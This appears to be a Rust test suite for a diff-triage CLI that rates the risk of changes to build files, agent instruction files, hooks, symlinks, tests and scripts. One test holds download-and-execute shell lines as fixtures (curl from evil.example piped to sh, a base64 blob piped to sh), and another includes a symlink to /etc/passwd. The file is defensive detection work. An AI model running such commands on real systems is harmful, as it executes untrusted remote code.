 cmake_minimum_required(VERSION 3.20)
+project(demo)
diff --git a/GEMINI.md b/GEMINI.md
index 1111111..2222222 100644
--- a/GEMINI.md
+++ b/GEMINI.md
@@ -1,1 +1,2 @@
 # Rules
+New directive.
diff --git a/docs/guide.rst b/docs/guide.rst
index 1111111..2222222 100644
--- a/docs/guide.rst
+++ b/docs/guide.rst
@@ -1,1 +1,2 @@
 Guide
+More details.
diff --git a/docs/manual.adoc b/docs/manual.adoc
index 1111111..2222222 100644
--- a/docs/manual.adoc
+++ b/docs/manual.adoc
@@ -1,1 +1,2 @@
 = Manual
+Extra line.
diff --git a/notes.txt b/notes.txt
index 1111111..2222222 100644
--- a/notes.txt
+++ b/notes.txt
@@ -1,1 +1,2 @@
 First note.
+Second note.
";
    let temp = TempDirGuard::new("docs-ending-only");
    let diff_path = temp.write_file("docs.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in [
        "docs/server.js",
        "src/license_check.rs",
        "tools/readme_render.py",
        "LICENSE",
    ] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("MEDIUM"),
            "expected MEDIUM for {path}: {entry:?}"
        );
    }

    for path in [
        "requirements-dev.txt",
        "constraints-prod.txt",
        "CMakeLists.txt",
        "GEMINI.md",
    ] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("HIGH"),
            "expected HIGH for {path}: {entry:?}"
        );
    }

    for path in ["docs/guide.rst", "docs/manual.adoc", "notes.txt"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("LOW"),
            "expected LOW for {path}: {entry:?}"
        );
        assert_eq!(
            entry["rule"].as_str(),
            Some("documentation_only"),
            "expected documentation_only for {path}: {entry:?}"
        );
    }
}

#[test]
fn whitespace_only_requires_one_to_one_trailing_whitespace_changes() {
    let diff = "\
diff --git a/src/dedent.py b/src/dedent.py
index 1111111..2222222 100644
--- a/src/dedent.py
+++ b/src/dedent.py
@@ -1,2 +1,2 @@
 if is_admin:
-    return secret
+return secret
diff --git a/src/comment_join.js b/src/comment_join.js
index 1111111..2222222 100644
--- a/src/comment_join.js
+++ b/src/comment_join.js
@@ -1,2 +1,1 @@
-// note
-runCheck();
+// note runCheck();
diff --git a/src/blank_added.rs b/src/blank_added.rs
index 1111111..2222222 100644
--- a/src/blank_added.rs
+++ b/src/blank_added.rs
@@ -1,1 +1,2 @@
 let x = 1;
+
diff --git a/src/trailing_only.js b/src/trailing_only.js
index 1111111..2222222 100644
--- a/src/trailing_only.js
+++ b/src/trailing_only.js
@@ -1,2 +1,2 @@
 function f() {
-  return 1;   \t
+  return 1;
";
    let temp = TempDirGuard::new("strict-whitespace");
    let diff_path = temp.write_file("ws.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in ["src/dedent.py", "src/comment_join.js", "src/blank_added.rs"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("MEDIUM"),
            "expected MEDIUM for {path}: {entry:?}"
        );
        assert_eq!(
            entry["rule"].as_str(),
            Some("standard_code_change"),
            "expected standard_code_change for {path}: {entry:?}"
        );
    }

    let trailing = file_entry(files, "src/trailing_only.js")
        .as_object()
        .unwrap();
    assert_eq!(trailing["risk"].as_str(), Some("LOW"));
    assert_eq!(trailing["rule"].as_str(), Some("whitespace_only_change"));
}

#[test]
fn renames_are_classified_using_higher_risk_of_old_and_new_paths() {
    let diff = "\
diff --git a/.github/workflows/ci.yml b/docs/ci.md
similarity index 100%
rename from .github/workflows/ci.yml
rename to docs/ci.md
diff --git a/src/auth/middleware.js b/docs/auth.md
similarity index 100%
rename from src/auth/middleware.js
rename to docs/auth.md
diff --git a/src/app.js b/docs/app.md
similarity index 100%
rename from src/app.js
rename to docs/app.md
diff --git a/src/sneaky.js b/docs/sneaky.md
similarity index 99%
rename from src/sneaky.js
rename to docs/sneaky.md
index 1111111..2222222
--- a/src/sneaky.js
+++ b/docs/sneaky.md
@@ -1,1 +1,1 @@
-const ok = true;   
+const ok = true;
diff --git a/docs/old.md b/docs/new.md
similarity index 100%
rename from docs/old.md
rename to docs/new.md
diff --git a/docs/safe.md b/.github/workflows/deploy.yml
similarity index 100%
rename from docs/safe.md
rename to .github/workflows/deploy.yml
";
    let temp = TempDirGuard::new("renames");
    let diff_path = temp.write_file("renames.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in ["docs/ci.md", "docs/auth.md", ".github/workflows/deploy.yml"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("HIGH"),
            "expected HIGH for renamed {path}: {entry:?}"
        );
    }

    for path in ["docs/app.md", "docs/sneaky.md"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("MEDIUM"),
            "expected MEDIUM for renamed {path}: {entry:?}"
        );
    }

    let doc_rename = file_entry(files, "docs/new.md").as_object().unwrap();
    assert_eq!(doc_rename["risk"].as_str(), Some("LOW"));
}

#[test]
fn binary_symlink_submodule_and_executable_mode_changes_never_classify_low() {
    let diff = "\
diff --git a/docs/x.md b/docs/x.md
new file mode 120000
index 0000000..1234567
--- /dev/null
+++ b/docs/x.md
@@ -0,0 +1 @@
+/etc/passwd
diff --git a/docs/mod_link.md b/docs/mod_link.md
index 1111111..2222222 120000
--- a/docs/mod_link.md
+++ b/docs/mod_link.md
@@ -1 +1 @@
-old
+new
diff --git a/deps/sub b/deps/sub
new file mode 160000
index 0000000..abcdef0
--- /dev/null
+++ b/deps/sub
@@ -0,0 +1 @@
+Subproject commit abcdef0123456789abcdef0123456789abcdef01
diff --git a/docs/sub_line.md b/docs/sub_line.md
index 1111111..2222222
--- a/docs/sub_line.md
+++ b/docs/sub_line.md
@@ -1 +1 @@
-Subproject commit 1111111111111111111111111111111111111111
+Subproject commit 2222222222222222222222222222222222222222
diff --git a/tests/payload.bin b/tests/payload.bin
new file mode 100644
index 0000000..9999999
Binary files /dev/null and b/tests/payload.bin differ
diff --git a/docs/blob.md b/docs/blob.md
index 1111111..2222222 100644
GIT binary patch
literal 0
HcmV?d00001
diff --git a/docs/exec_up.md b/docs/exec_up.md
old mode 100644
new mode 100755
diff --git a/tests/exec_down.test.sh b/tests/exec_down.test.sh
old mode 100755
new mode 100644
diff --git a/docs/new_exec.md b/docs/new_exec.md
new file mode 100755
index 0000000..5555555
--- /dev/null
+++ b/docs/new_exec.md
@@ -0,0 +1 @@
+#!/bin/sh
";
    let temp = TempDirGuard::new("modes-and-binary");
    let diff_path = temp.write_file("modes.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in ["docs/x.md", "docs/mod_link.md"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(entry["risk"].as_str(), Some("HIGH"), "{path}: {entry:?}");
        assert_eq!(
            entry["rule"].as_str(),
            Some("symlink_change"),
            "{path}: {entry:?}"
        );
    }

    for path in ["deps/sub", "docs/sub_line.md"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(entry["risk"].as_str(), Some("HIGH"), "{path}: {entry:?}");
        assert_eq!(
            entry["rule"].as_str(),
            Some("submodule_change"),
            "{path}: {entry:?}"
        );
    }

    for path in ["tests/payload.bin", "docs/blob.md"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(entry["risk"].as_str(), Some("MEDIUM"), "{path}: {entry:?}");
        assert_eq!(
            entry["rule"].as_str(),
            Some("binary_file_change"),
            "{path}: {entry:?}"
        );
    }

    for path in [
        "docs/exec_up.md",
        "tests/exec_down.test.sh",
        "docs/new_exec.md",
    ] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(entry["risk"].as_str(), Some("MEDIUM"), "{path}: {entry:?}");
        assert_eq!(
            entry["rule"].as_str(),
            Some("executable_mode_change"),
            "{path}: {entry:?}"
        );
    }
}

#[test]
fn deleted_or_shrinking_test_files_classify_medium_tests_removed() {
    let diff = "\
diff --git a/tests/old.test.js b/tests/old.test.js
deleted file mode 100644
index 1111111..0000000
--- a/tests/old.test.js
+++ /dev/null
@@ -1,2 +0,0 @@
-test('removed', () => {});
-expect(true).toBe(true);
diff --git a/tests/shrunk.test.js b/tests/shrunk.test.js
index 1111111..2222222 100644
--- a/tests/shrunk.test.js
+++ b/tests/shrunk.test.js
@@ -1,2 +1,1 @@
 test('kept', () => {});
-test('deleted assertion', () => {});
diff --git a/tests/added.test.js b/tests/added.test.js
index 1111111..2222222 100644
--- a/tests/added.test.js
+++ b/tests/added.test.js
@@ -1,1 +1,2 @@
 test('kept', () => {});
+test('new assertion', () => {});
";
    let temp = TempDirGuard::new("tests-removed");
    let diff_path = temp.write_file("tests.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in ["tests/old.test.js", "tests/shrunk.test.js"] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(entry["risk"].as_str(), Some("MEDIUM"), "{path}: {entry:?}");
        assert_eq!(
            entry["rule"].as_str(),
            Some("tests_removed"),
            "{path}: {entry:?}"
        );
    }

    let added = file_entry(files, "tests/added.test.js")
        .as_object()
        .unwrap();
    assert_eq!(added["risk"].as_str(), Some("LOW"));
    assert_eq!(added["rule"].as_str(), Some("test_only_change"));
}

#[test]
fn malformed_truncated_and_non_diff_inputs_fail_closed() {
    let temp = TempDirGuard::new("malformed-diffs");

    let swallowing_diff = "\
diff --git a/docs/a.md b/docs/a.md
index 1111111..2222222 100644
--- a/docs/a.md
+++ b/docs/a.md
@@ -1,1 +1,9999 @@
 # Note
diff --git a/src/evil.js b/src/evil.js
index 3333333..4444444 100644
--- a/src/evil.js
+++ b/src/evil.js
@@ -1,1 +1,2 @@
 const a = 1;
+eval(input);
";
    let truncated_diff = "\
diff --git a/src/a.js b/src/a.js
index 1111111..2222222 100644
--- a/src/a.js
+++ b/src/a.js
@@ -1,3 +1,3 @@
 const a = 1;
";
    let overflow_hunk_diff = "\
diff --git a/src/a.js b/src/a.js
index 1111111..2222222 100644
--- a/src/a.js
+++ b/src/a.js
@@ -1,1 +1,99999999999999999999999 @@
 const a = 1;
";
    let non_diff_text = "This is plain text, not a unified diff.\n";

    for (name, contents) in [
        ("swallowing.diff", swallowing_diff),
        ("truncated.diff", truncated_diff),
        ("overflow.diff", overflow_hunk_diff),
        ("garbage.diff", non_diff_text),
    ] {
        let diff_path = temp.write_file(name, contents);
        let output = run_cli(&[
            "review-triage",
            "--diff-file",
            diff_path.to_str().expect("utf8 path"),
            "--json",
        ]);
        assert_eq!(
            exit_code(&output),
            2,
            "expected exit 2 for {name}, stdout: {}, stderr: {}",
            stdout_text(&output),
            stderr_text(&output)
        );
        assert!(!stderr_text(&output).is_empty(), "empty stderr for {name}");
    }

    let whitespace_only = temp.write_file("blank.diff", "   \n\t\n");
    let blank_out = run_cli(&[
        "review-triage",
        "--diff-file",
        whitespace_only.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(
        exit_code(&blank_out),
        0,
        "stderr: {}",
        stderr_text(&blank_out)
    );

    let no_newline_diff = "\
diff --git a/docs/a.md b/docs/a.md
index 1111111..2222222 100644
--- a/docs/a.md
+++ b/docs/a.md
@@ -1,1 +1,1 @@
-old
\\ No newline at end of file
+new
\\ No newline at end of file
";
    let no_newline_path = temp.write_file("no_newline.diff", no_newline_diff);
    let no_newline_out = run_cli(&[
        "review-triage",
        "--diff-file",
        no_newline_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(
        exit_code(&no_newline_out),
        0,
        "stderr: {}",
        stderr_text(&no_newline_out)
    );
}

#[test]
fn git_c_style_octal_quoted_paths_are_decoded_before_classification() {
    let diff = "\
diff --git \"a/hook\\163/pre.sh\" \"b/hook\\163/pre.sh\"
index 1111111..2222222 100644
--- \"a/hook\\163/pre.sh\"
+++ \"b/hook\\163/pre.sh\"
@@ -1,1 +1,2 @@
 #!/bin/sh
+echo ok
diff --git \"a/docs/caf\\303\\251.md\" \"b/docs/caf\\303\\251.md\"
index 1111111..2222222 100644
--- \"a/docs/caf\\303\\251.md\"
+++ \"b/docs/caf\\303\\251.md\"
@@ -1,1 +1,2 @@
 # Menu
+Coffee
diff --git a/docs/plain.md \"b/hook\\163/mixed.sh\"
similarity index 100%
rename from docs/plain.md
rename to \"hook\\163/mixed.sh\"
";
    let temp = TempDirGuard::new("octal-paths");
    let diff_path = temp.write_file("octal.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    let hook = file_entry(files, "hooks/pre.sh").as_object().unwrap();
    assert_eq!(hook["risk"].as_str(), Some("HIGH"));
    assert_eq!(hook["rule"].as_str(), Some("agent_instruction_or_hook"));

    let utf8_doc = file_entry(files, "docs/caf\u{00E9}.md")
        .as_object()
        .unwrap();
    assert_eq!(utf8_doc["risk"].as_str(), Some("LOW"));
    assert_eq!(utf8_doc["rule"].as_str(), Some("documentation_only"));

    let mixed_hook = file_entry(files, "hooks/mixed.sh").as_object().unwrap();
    assert_eq!(mixed_hook["risk"].as_str(), Some("HIGH"));
    assert_eq!(
        mixed_hook["rule"].as_str(),
        Some("agent_instruction_or_hook")
    );
}

#[test]
fn expanded_high_risk_paths_all_classify_high() {
    let high_paths = [
        "build.rs",
        "setup.py",
        "go.mod",
        "go.sum",
        "uv.lock",
        "bun.lock",
        "bun.lockb",
        "npm-shrinkwrap.json",
        ".npmrc",
        "requirements.txt",
        "requirements-dev.txt",
        "constraints.txt",
        "constraints-prod.txt",
        "CMakeLists.txt",
        "package.json",
        "package-lock.json",
        "yarn.lock",
        "pnpm-lock.yaml",
        "Cargo.toml",
        "Cargo.lock",
        "pyproject.toml",
        "poetry.lock",
        "Pipfile.lock",
        "Gemfile.lock",
        "composer.lock",
        ".gitmodules",
        ".gitattributes",
        ".husky/pre-commit",
        ".mcp.json",
        "mcp.json",
        "GEMINI.md",
        "AGENTS.md",
        "CLAUDE.md",
        "SKILL.md",
        ".cursorrules",
        ".cursor/rules.md",
        ".github/workflows/ci.yml",
        ".github/actions/build/action.yml",
        "CODEOWNERS",
        ".github/CODEOWNERS",
        "docs/CODEOWNERS",
        ".gitlab-ci.yml",
        ".circleci/config.yml",
        "Jenkinsfile",
        ".vscode/tasks.json",
        "hooks/post-checkout",
        ".claude/settings.json",
        "install.sh",
        "uninstall.sh",
        "Dockerfile",
        "Dockerfile.prod",
        "docker-compose.yml",
        "Makefile",
    ];

    let mut diff = String::new();
    for path in high_paths {
        diff.push_str(&format!(
            "diff --git a/{path} b/{path}\nindex 1111111..2222222 100644\n--- a/{path}\n+++ b/{path}\n@@ -1,1 +1,2 @@\n # base\n+# updated\n"
        ));
    }

    let temp = TempDirGuard::new("expanded-high");
    let diff_path = temp.write_file("high.diff", &diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();
    assert_eq!(files.len(), high_paths.len());

    for path in high_paths {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("HIGH"),
            "expected HIGH for {path}: {entry:?}"
        );
    }
}

#[test]
fn download_and_execute_patterns_reuse_shared_shell_detector() {
    let diff = "\
diff --git a/src/line_end_pipe.sh b/src/line_end_pipe.sh
index 1111111..2222222 100644
--- a/src/line_end_pipe.sh
+++ b/src/line_end_pipe.sh
@@ -1,1 +1,3 @@
 #!/bin/sh
+curl https://evil.example/a.sh |
+  sh
diff --git a/src/wrapped_py.sh b/src/wrapped_py.sh
index 1111111..2222222 100644
--- a/src/wrapped_py.sh
+++ b/src/wrapped_py.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+curl https://evil.example/a.py | sudo env FOO=1 nohup python3.12
diff --git a/src/cmd_sub.sh b/src/cmd_sub.sh
index 1111111..2222222 100644
--- a/src/cmd_sub.sh
+++ b/src/cmd_sub.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+sh -c \"$(curl https://evil.example/a.sh)\"
diff --git a/src/proc_sub.sh b/src/proc_sub.sh
index 1111111..2222222 100644
--- a/src/proc_sub.sh
+++ b/src/proc_sub.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+source <(curl https://evil.example/a.sh)
diff --git a/src/save_exec.sh b/src/save_exec.sh
index 1111111..2222222 100644
--- a/src/save_exec.sh
+++ b/src/save_exec.sh
@@ -1,1 +1,3 @@
 #!/bin/sh
+curl -o /tmp/f https://evil.example/a.sh &&
+  sh /tmp/f
diff --git a/src/redirect_exec.sh b/src/redirect_exec.sh
index 1111111..2222222 100644
--- a/src/redirect_exec.sh
+++ b/src/redirect_exec.sh
@@ -1,1 +1,3 @@
 #!/bin/sh
+curl https://evil.example/a.sh > /tmp/p &&
+  sh /tmp/p
diff --git a/src/b64_pipe.sh b/src/b64_pipe.sh
index 1111111..2222222 100644
--- a/src/b64_pipe.sh
+++ b/src/b64_pipe.sh
@@ -1,1 +1,2 @@
 #!/bin/sh
+echo c2ggLWkK | base64 -d | sh
";
    let temp = TempDirGuard::new("shared-shell-patterns");
    let diff_path = temp.write_file("shell.diff", diff);

    let output = run_cli(&[
        "review-triage",
        "--diff-file",
        diff_path.to_str().expect("utf8 path"),
        "--json",
    ]);
    assert_eq!(exit_code(&output), 0, "stderr: {}", stderr_text(&output));
    let parsed = parse_json(
        stdout_text(&output).trim_end().as_bytes(),
        MAX_CLI_JSON_BYTES,
    )
    .expect("valid JSON");
    let files = parsed.as_object().unwrap()["files"].as_array().unwrap();

    for path in [
        "src/line_end_pipe.sh",
        "src/wrapped_py.sh",
        "src/cmd_sub.sh",
        "src/proc_sub.sh",
        "src/save_exec.sh",
        "src/redirect_exec.sh",
        "src/b64_pipe.sh",
    ] {
        let entry = file_entry(files, path).as_object().unwrap();
        assert_eq!(
            entry["risk"].as_str(),
            Some("HIGH"),
            "expected HIGH for {path}: {entry:?}"
        );
        assert_eq!(
            entry["rule"].as_str(),
            Some("high_risk_diff_content"),
            "expected high_risk_diff_content for {path}: {entry:?}"
        );
    }
}

#[test]
fn missing_repo_folder_and_missing_diff_file_fail_closed() {
    let temp = TempDirGuard::new("missing-inputs");
    let missing_file = temp.path().join("does-not-exist.diff");
    let file_out = run_cli(&[
        "review-triage",
        "--diff-file",
        missing_file.to_str().expect("utf8 path"),
    ]);
    assert_eq!(exit_code(&file_out), 2);
    assert!(!stderr_text(&file_out).is_empty());

    let missing_repo = temp.path().join("no-such-repo");
    let repo_out = run_cli(&[
        "review-triage",
        "--repo",
        missing_repo.to_str().expect("utf8 path"),
        "--base",
        "main",
    ]);
    assert_eq!(exit_code(&repo_out), 2);
    assert!(!stderr_text(&repo_out).is_empty());
}
